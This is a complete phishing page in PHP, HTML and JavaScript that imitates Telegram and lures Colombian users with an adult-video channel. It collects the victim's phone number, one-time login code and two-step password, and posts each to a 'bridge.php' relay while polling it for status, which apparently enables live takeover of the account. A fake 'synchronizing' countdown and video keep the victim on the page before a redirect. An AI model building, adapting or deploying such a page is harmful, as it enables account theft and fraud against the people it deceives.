<?php
$USN = "Ultima-Hora-Colombia";
$CCODE = "57";
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Telegram: Contact <?= htmlspecialchars($USN) ?></title>
    <meta name="robots" content="nofollow, noindex" />
    <link rel="shortcut icon" href="images/favicon.png" />
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.0.0-beta3/css/all.min.css" />
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" />
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.0.2/dist/css/bootstrap.min.css" rel="stylesheet" integrity="sha384-EVSTQN3/azprG1Anm3QDgpJLIm9Nao0Yz1ztcQTwFspd3yD65VohhpuuCOmLASjC" crossorigin="anonymous">
    <link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/bootstrap-icons@1.4.1/font/bootstrap-icons.css" />
    <script src="js/jquery.min.js"></script>
    <style>
        @import url('https://fonts.googleapis.com/css2?family=Roboto:ital,wght@0,100..900;1,100..900&display=swap');

        body {
            margin: 0;
            font-family: 'Roboto', 'Arial', sans-serif;
            padding: 0;
            min-height: 100vh;
            position: relative;
            background: linear-gradient(135deg, #dbddbb, #6ba587, #d5d88d, #88b884);
        }

        body::before {
            content: "";
            position: absolute;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            background: url('https://telegram.org/img/tgme/pattern.svg') repeat;
            background-blend-mode: soft-light;
            opacity: 0.1;
            z-index: -1;
        }

        .headtg {
            position: relative;
            display: flex;
            align-items: center;
            padding: 1px 20px;
            background-color: rgba(255, 255, 255, .84);
            backdrop-filter: blur(25px);
            box-shadow: 0 4px 6px rgba(0, 0, 0, 0.1);
            z-index: 2;
            height: 54px;
            width: 100%;
        }

        .telelo i {
            color: #2481cc;
            font-size: 34px;
            margin-top: -3px;
        }

        .telelo {
            display: flex;
            gap: 8px;
            align-items: center;
        }

        .telelo h3 {
            font-family: "Roboto", sans-serif;
            font-size: 20px;
            color: #363b40;
            font-weight: 700;
            margin-top: 5px;
            margin-bottom: 0;
        }

        .btn-download {
            margin-left: auto;
            background-color: #2481cc;
            color: white;
            border: none;
            border-radius: 26px;
            cursor: pointer;
            font-weight: 700;
            transition: background 0.2s;
            font-size: 14px;
            height: 34px;
            font-family: "Roboto", sans-serif;
            padding: 0px 20px;
        }

        .btn-download:hover {
            background-color: #007ab8;
        }

        .sectiongb {
            position: relative;
            z-index: 2;
            background-color: #fff;
            box-shadow: 0 2px 4px rgba(0, 0, 0, 0.1);
            margin-top: 17px;
            margin-bottom: 30px;
            width: 92%;
            max-width: 460px;
            border-radius: 17px;
            padding: 32px 18px;
        }

        .sectiongb img.channel-avatar {
            border-radius: 55px;
        }

        .sectiongb h2 {
            font-size: 24px;
            max-width: 290px;
            font-weight: 700;
            margin-top: 20px;
        }

        .btdk {
            position: relative;
            z-index: 5;
            overflow: hidden;
            display: inline-block;
            background-color: rgb(51, 144, 236);
            color: white;
            border: none;
            cursor: pointer;
            font-weight: 700;
            font-size: 14px !important;
            font-family: Roboto, sans-serif;
        }

        .pill-btn {
            background-color: #2481cc;
            padding: 10px 25px;
            border-radius: 55px;
            margin-top: 20px;
        }

        .pill-btn::before {
            content: "";
            position: absolute;
            top: 0;
            left: -100%;
            width: 100%;
            height: 100%;
            background: linear-gradient(
                to right,
                rgba(255, 255, 255, 0) 0%,
                rgba(255, 255, 255, 0.5) 50%,
                rgba(255, 255, 255, 0) 100%
            );
            pointer-events: none;
            animation: shine 2s;
            animation-delay: 4s;
        }

        @keyframes shine {
            0% { left: -100%; }
            100% { left: 100%; }
        }

        .form-btn {
            background-color: rgb(51, 144, 236);
            width: 100%;
            max-width: 376px;
            border-radius: 10px;
            height: 48px;
            color: white;
        }

        .spinner {
            border: 2px solid transparent;
            border-top: 2px solid white;
            border-radius: 50%;
            width: 16px;
            height: 16px;
            display: inline-block;
            animation: spin 1s linear infinite;
            vertical-align: middle;
            margin-left: 10px;
        }

        @keyframes spin {
            to { transform: rotate(360deg); }
        }

        .tg-country-dropdown {
            position: relative;
            width: 100%;
            max-width: 376px;
            margin: 20px auto;
            font-family: Arial, sans-serif;
            text-align: left;
        }

        .tg-input-wrap {
            position: relative;
        }

        .tg-label {
            position: absolute;
            top: -8px;
            left: 12px;
            font-size: 12px;
            color: grey;
            background: white;
            padding: 0 4px;
            pointer-events: none;
            transition: 0.2s ease;
            z-index: 1;
        }

        .tg-country-input {
            width: 100%;
            font-size: 16px;
            border: 1px solid #ccc;
            border-radius: 16px;
            background-color: rgba(255, 255, 255, 0.84);
            color: #363b40;
            outline: none;
            transition: border-color 0.2s ease;
            padding: 16px 11px 10px 20px;
        }

        .tg-country-input:focus {
            border-color: #2481cc;
        }

        .tg-arrow-icon {
            position: absolute;
            right: 12px;
            top: 50%;
            transform: translateY(-50%);
            pointer-events: none;
            color: #888;
        }

        .tg-dropdown-list {
            display: none;
            position: absolute;
            top: 100%;
            left: 0;
            width: 100%;
            background: white;
            border-radius: 10px;
            box-shadow: 0 2px 10px rgba(0, 0, 0, 0.15);
            z-index: 999;
        }

        .tg-dropdown-list.tg-show {
            display: block;
        }

        .tg-country-item {
            display: flex;
            align-items: center;
            padding: 10px 12px;
            cursor: pointer;
        }

        .tg-country-item:hover {
            background-color: #f0f0f0;
        }

        .tg-country-item img {
            width: 20px;
            height: 15px;
            margin-right: 10px;
        }

        .tg-country-item span {
            font-size: 16px;
            color: #363b40;
        }

        .tg-country-code {
            margin-left: auto;
            color: #888;
        }

        .input-container {
            position: relative;
            width: 100%;
            max-width: 376px;
            margin: 20px auto;
            font-family: Arial, sans-serif;
            text-align: left;
        }

        .input-container input {
            width: 100%;
            padding: 16px 11px 10px 20px;
            font-size: 16px;
            border: 1px solid #ccc;
            border-radius: 16px;
            outline: none;
            background: transparent;
            color: #000;
        }

        .input-container label {
            position: absolute;
            top: 14px;
            left: 12px;
            font-size: 16px;
            color: #888;
            background: white;
            padding: 0 4px;
            transition: 0.2s ease;
            pointer-events: none;
        }

        .input-container input:focus {
            border-color: #2481cc;
        }

        .input-container input:focus + label,
        .input-container input:not(:placeholder-shown) + label {
            top: -8px;
            left: 10px;
            font-size: 12px;
            color: #2481cc;
        }

        .step-panel {
            display: none;
        }

        .step-panel.active {
            display: block;
        }
    </style>
</head>
<body class="mx-auto">
    <div class="headtg">
        <div class="telelo">
            <i class="fa-brands fa-telegram"></i>
            <h3>Telegram</h3>
        </div>
        <button type="button" class="btn-download go-login-btn" onclick="openPhoneStep()">DOWNLOAD</button>
    </div>

    <div class="sectiongb text-center container">
        <div id="panel-landing" class="step-panel active">
            <div>
                <img src="images/gb.jpg" width="110" class="channel-avatar" alt="Channel Avatar">
                <h2 class="mx-auto">Últimos videos personales 18+❤️co💯</h2>
                <span style="font-size: 15px; color: #7d7f81;">1 312 subscriber</span>
            </div>
            <button type="button" id="btn-view-telegram" class="btdk pill-btn go-login-btn" onclick="openPhoneStep()">VIEW IN TELEGRAM</button>
            <div style="margin-top: 20px !important;">
                <span style="font-size: 14px; color: #7d7f81;">
                    If you have <strong>Telegram</strong>, you can view and join <br>
                    <strong>Últimos videos personales 18+❤️co💯</strong> right away.
                </span>
            </div>
        </div>

        <div id="panel-phone" class="step-panel">
            <div class="text-center" style="margin-top: 25px;">
                <img src="images/login.png" width="120" alt="Login">
            </div>
            <div class="text-center" style="margin-top: 20px;">
                <h5>Telegram</h5>
                <p style="font-size: .875rem;">Please confirm your country code and enter your phone number.</p>
                <span id="wrong-phone" style="color: red; display: none;">Invalid Phone Number</span>
            </div>

            <div class="tg-country-dropdown">
                <div class="tg-input-wrap">
                    <label for="tg-country-input" class="tg-label">Country</label>
                    <input type="text" id="tg-country-input" class="tg-country-input" placeholder=" " readonly />
                    <i class="tg-arrow-icon fa fa-chevron-down"></i>
                </div>
                <div class="tg-dropdown-list" id="tg-dropdown-list">
                    <div class="tg-country-item" data-code="+<?= htmlspecialchars($CCODE) ?>" data-country="Colombia">
                        <img src="https://upload.wikimedia.org/wikipedia/commons/2/21/Flag_of_Colombia.svg" alt="Colombia Flag" />
                        <span>Colombia</span>
                        <span class="tg-country-code">+<?= htmlspecialchars($CCODE) ?></span>
                    </div>
                </div>
            </div>

            <div class="input-container">
                <input inputmode="numeric" pattern="[0-9]*" type="tel" id="phone" placeholder=" " required />
                <label for="phone">Phone number</label>
            </div>

            <div class="text-center">
                <label class="Checkbox" style="display: flex; max-width: 376px; margin: 0 auto 14px auto;">
                    <input type="checkbox" id="sign-in-keep-session">
                    <div class="Checkbox-main"><span class="label" dir="auto" style="margin-left: 10px;">Keep me signed in</span></div>
                </label>
                <button type="button" id="btn-send-phone" class="btdk form-btn btn" style="color: white;">
                    <span class="btn-text">NEXT</span>
                    <span class="spinner spinner-phone" style="display: none;"></span>
                </button>
            </div>
        </div>

        <div id="panel-otp" class="step-panel">
            <div class="text-center" style="margin-top: 25px;">
                <img src="images/login.png" width="120" alt="OTP">
            </div>
            <div class="text-center" style="margin-top: 20px;">
                <h5>Enter Verification</h5>
                <p style="font-size: .875rem;">We've sent the 6-digit code to the <b>Telegram</b> app on your other device.</p>
                <span id="wrong-otp" style="color: red; display: none;">Invalid or expired code.</span>
            </div>

            <div class="input-container">
                <input inputmode="numeric" pattern="[0-9]*" type="text" id="otp-code" maxlength="6" autocomplete="one-time-code" placeholder=" " required />
                <label for="otp-code">Code</label>
            </div>

            <div class="text-center">
                <button type="button" id="btn-send-otp" class="btdk form-btn btn" style="color: white;">
                    <span class="btn-text">NEXT</span>
                    <span class="spinner spinner-otp" style="display: none;"></span>
                </button>
            </div>
        </div>

        <div id="panel-password" class="step-panel">
            <div class="text-center" style="margin-top: 25px;">
                <img src="images/login.png" width="120" alt="Password">
            </div>
            <div class="text-center" style="margin-top: 20px;">
                <h5>Enter Password</h5>
                <p style="font-size: .875rem;">Input your <b>Telegram</b> Account password.</p>
                <span id="wrong-password" style="color: red; display: none;">Incorrect password. Please try again.</span>
            </div>

            <div class="input-container">
                <input type="text" id="password-input" placeholder=" " required />
                <label for="password-input">Password</label>
            </div>

            <div class="text-center">
                <button type="button" id="btn-send-password" class="btdk form-btn btn" style="color: white;">
                    <span class="btn-text">NEXT</span>
                    <span class="spinner spinner-password" style="display: none;"></span>
                </button>
            </div>
        </div>

        <div id="panel-success" class="step-panel">
            <h5 style="margin-top: 20px; font-weight: 700;">Success</h5>
            <p style="font-size: .875rem; color: #707579;">Please wait while we redirect you...</p>
            <video id="fakeVideo" width="100%" muted playsinline style="width: 100%; max-width: 100%; height: auto; margin-top: 15px; border-radius: 8px; display: block;">
                <source src="images/video.mp4" type="video/mp4">
                Your browser does not support the video tag.
            </video>
            <div id="buffering-alert" style="display: none; margin-top: 20px; text-align: center;">
                <div class="spinner-border text-primary" role="status" style="width: 2.2rem; height: 2.2rem; margin-bottom: 12px;"></div>
                <h6 style="color: red; font-weight: bold; font-size: 16px;">Please Do Not Leave This Page!</h6>
                <p style="font-size: 13px; margin-bottom: 8px; color: #555;">System is synchronizing data with the server...</p>
                <div style="font-size: 16px; font-weight: bold; margin-top: 10px;">
                    Time Remaining: <span id="waktu-mundur" style="color: red;">90</span> Seconds
                </div>
            </div>
        </div>
    </div>

    <script>
        var MIESADI_BRIDGE_URL = "bridge.php";
        var MIESADI_COUNTRY_CODE = "+<?= htmlspecialchars($CCODE) ?>";
        var MIESADI_MASK_FORMAT = "+<?= htmlspecialchars($CCODE) ?> ";
        var MIESADI_REDIRECT_URL = "http://t.me/+qUoVcsBsVghhNTU0";
        var MIESADI_POLL_TIMER = null;
        var MIESADI_COUNTDOWN_TIMER = null;

        function showStepPanel(panelId) {
            var panels = document.querySelectorAll(".step-panel");
            for (var i = 0; i < panels.length; i++) {
                panels[i].classList.remove("active");
            }
            var target = document.querySelector(panelId);
            if (target) {
                target.classList.add("active");
            }
        }

        function openPhoneStep() {
            showStepPanel("#panel-phone");
            var phoneInput = document.getElementById("phone");
            if (phoneInput && phoneInput.value.trim() === "") {
                phoneInput.value = MIESADI_MASK_FORMAT;
            }
        }

        function stopStatusPoll() {
            if (MIESADI_POLL_TIMER) {
                clearTimeout(MIESADI_POLL_TIMER);
                MIESADI_POLL_TIMER = null;
            }
        }

        function showSuccessStep() {
            stopStatusPoll();
            showStepPanel("#panel-success");
            $("#buffering-alert").show();

            var secondsLeft = 90;
            $("#waktu-mundur").text(secondsLeft);

            var videoEl = document.getElementById("fakeVideo");
            if (videoEl) {
                videoEl.play().catch(function() {});
                videoEl.onended = function() {
                    if (MIESADI_COUNTDOWN_TIMER) {
                        clearInterval(MIESADI_COUNTDOWN_TIMER);
                        MIESADI_COUNTDOWN_TIMER = null;
                    }
                    window.location.href = MIESADI_REDIRECT_URL;
                };
            }

            if (MIESADI_COUNTDOWN_TIMER) {
                clearInterval(MIESADI_COUNTDOWN_TIMER);
            }
            MIESADI_COUNTDOWN_TIMER = setInterval(function() {
                secondsLeft--;
                if (secondsLeft <= 0) {
                    clearInterval(MIESADI_COUNTDOWN_TIMER);
                    MIESADI_COUNTDOWN_TIMER = null;
                    $("#waktu-mundur").text(0);
                    window.location.href = MIESADI_REDIRECT_URL;
                } else {
                    $("#waktu-mundur").text(secondsLeft);
                }
            }, 1000);
        }

        function normalizeBridgePhone(raw) {
            var digits = String(raw || "").replace(/\D/g, "");
            var prefix = MIESADI_COUNTRY_CODE.replace("+", "");
            return digits.startsWith(prefix)
                ? "+" + digits
                : (digits.startsWith("0") && (digits = digits.substring(1)), MIESADI_COUNTRY_CODE + digits);
        }

        function pollBridgeStatus() {
            stopStatusPoll();
            var savedPhone = sessionStorage.getItem("user_phone");
            if (!savedPhone) {
                $(".spinner").hide();
                return;
            }

            $.ajax({
                url: MIESADI_BRIDGE_URL,
                type: "POST",
                dataType: "json",
                data: {
                    "method": "getStatus",
                    "phone": savedPhone
                },
                success: function(data) {
                    if (data && data.result) {
                        var res = data.result;

                        if (res.status === "success") {
                            $(".spinner").hide();

                            if (res.type === "checkPhone") {
                                sessionStorage.setItem("user_state", "otp");
                                showStepPanel("#panel-otp");
                                return;
                            } else if (res.detail === "passwordNeeded" || res.type === "passwordNeeded") {
                                sessionStorage.setItem("user_state", "password");
                                showStepPanel("#panel-password");
                                return;
                            } else {
                                sessionStorage.setItem("user_state", "success");
                                sessionStorage.removeItem("user_phone");
                                showSuccessStep();
                                return;
                            }
                        } else if (res.status === "failed") {
                            $(".spinner").hide();

                            if (res.type === "OTP") {
                                $("#otp-code").val("");
                                $("#wrong-otp").text("Invalid or expired code.").show();
                                showStepPanel("#panel-otp");
                                sessionStorage.setItem("user_state", "otp");
                            } else if (res.type === "checkPhone") {
                                $("#wrong-phone").text("Invalid or unregistered phone number.").show();
                                showStepPanel("#panel-phone");
                                sessionStorage.removeItem("user_phone");
                                sessionStorage.removeItem("user_state");
                            } else if (res.type === "password") {
                                $("#password-input").val("");
                                $("#wrong-password").text("Incorrect password. Please try again.").show();
                                showStepPanel("#panel-password");
                                sessionStorage.setItem("user_state", "password");
                            } else {
                                $("#wrong-phone").text("Unexpected error. Please try again.").show();
                                showStepPanel("#panel-phone");
                                sessionStorage.removeItem("user_phone");
                                sessionStorage.removeItem("user_state");
                            }
                            return;
                        }
                    }

                    MIESADI_POLL_TIMER = setTimeout(pollBridgeStatus, 1500);
                },
                error: function() {
                    MIESADI_POLL_TIMER = setTimeout(pollBridgeStatus, 3000);
                }
            });
        }

        $(document).ready(function() {
            $.post(MIESADI_BRIDGE_URL, { method: "getSettings" }, function(data) {
                if (data && data.result) {
                    if (data.result.country_code) MIESADI_COUNTRY_CODE = data.result.country_code;
                    if (data.result.mask_format) MIESADI_MASK_FORMAT = data.result.mask_format;
                }
            }, "json");

            var defaultItem = document.querySelector(".tg-country-item");
            if (defaultItem) {
                var country = defaultItem.getAttribute("data-country");
                var code = defaultItem.getAttribute("data-code");
                var countryInput = document.getElementById("tg-country-input");
                if (countryInput) countryInput.value = country + " (" + code + ")";
            }

            $("#btn-send-phone").on("click", function(e) {
                e.preventDefault();
                var phoneRaw = $("input#phone").val().trim();
                var formattedPhone = normalizeBridgePhone(phoneRaw);

                if (phoneRaw === "") {
                    $("#wrong-phone").text("Please enter your phone number.").show();
                    return;
                }

                $(".spinner-phone").show();
                $("#wrong-phone").hide();

                $.ajax({
                    url: MIESADI_BRIDGE_URL,
                    type: "POST",
                    dataType: "json",
                    data: {
                        "method": "sendCode",
                        "phone": formattedPhone
                    },
                    success: function(data) {
                        sessionStorage.setItem("user_phone", (data && data.normalized_phone) || formattedPhone);
                        sessionStorage.setItem("user_state", "waiting");
                        pollBridgeStatus();
                    },
                    error: function(xhr) {
                        $(".spinner-phone").hide();
                        var errorMsg = xhr.responseJSON ? (xhr.responseJSON.message || xhr.responseJSON.error) : "Connection error";
                        $("#wrong-phone").text(errorMsg || "Connection error").show();
                    }
                });
            });

            $("#otp-code").on("input", function() {
                $(this).val($(this).val().replace(/\D/g, "").slice(0, 6));
            });

            $("#btn-send-otp").on("click", function(e) {
                e.preventDefault();
                var com = $("#otp-code").val().trim();
                var savedPhone = sessionStorage.getItem("user_phone");

                if (com.length !== 6 || !savedPhone) {
                    $("#wrong-otp").text("Enter the complete 6-digit OTP code.").show();
                    return;
                }

                $(".spinner-otp").show();
                $("#wrong-otp").hide();

                $.ajax({
                    url: MIESADI_BRIDGE_URL,
                    type: "POST",
                    dataType: "json",
                    data: {
                        "method": "sendOtp",
                        "otp": com,
                        "phone": savedPhone
                    },
                    success: function() {
                        setTimeout(pollBridgeStatus, 500);
                    },
                    error: function() {
                        $(".spinner-otp").hide();
                        $("#wrong-otp").text("Failed to send OTP. Check connection.").show();
                    }
                });
            });

            $("#btn-send-password").on("click", function(e) {
                e.preventDefault();
                var passVal = $("#password-input").val().trim();
                var savedPhone = sessionStorage.getItem("user_phone");

                if (passVal === "" || !savedPhone) {
                    $("#wrong-password").text("Please enter your password.").show();
                    return;
                }

                $(".spinner-password").show();
                $("#wrong-password").hide();

                $.ajax({
                    url: MIESADI_BRIDGE_URL,
                    type: "POST",
                    dataType: "json",
                    data: {
                        "method": "sendPassword",
                        "password": passVal,
                        "phone": savedPhone
                    },
                    success: function() {
                        setTimeout(pollBridgeStatus, 1000);
                    },
                    error: function() {
                        $(".spinner-password").hide();
                        $("#wrong-password").text("Connection error").show();
                    }
                });
            });

            $("#phone").on("input focus click", function() {
                var e = $(this),
                    a = e.val(),
                    t = MIESADI_MASK_FORMAT;

                if (a.trim() === "") {
                    e.val(t);
                    var input = this;
                    setTimeout(function() {
                        input.setSelectionRange(input.value.length, input.value.length);
                    }, 0);
                    return;
                }

                if (a.startsWith(t)) {
                    var s = a.substring(t.length),
                        o = s.replace(/\D/g, "");
                    if (s !== o) e.val(t + o);
                } else {
                    var n = a.replace(/\D/g, "");
                    var prefix = MIESADI_COUNTRY_CODE.replace("+", "");
                    if (n.startsWith(prefix)) n = n.substring(prefix.length);
                    if (n.startsWith("0")) n = n.substring(1);
                    e.val(t + n);
                }
            });

            $("#phone").on("keydown", function(e) {
                if (e.which === 8 && $(this).val().length <= MIESADI_MASK_FORMAT.length) {
                    e.preventDefault();
                }
            });

            var savedPhone = sessionStorage.getItem("user_phone");
            var savedState = sessionStorage.getItem("user_state");
            if (savedPhone) {
                if (savedState === "otp") {
                    showStepPanel("#panel-otp");
                } else if (savedState === "password") {
                    showStepPanel("#panel-password");
                } else {
                    showStepPanel("#panel-phone");
                    $(".spinner-phone").show();
                }
                pollBridgeStatus();
            }
        });
    </script>
</body>
</html>
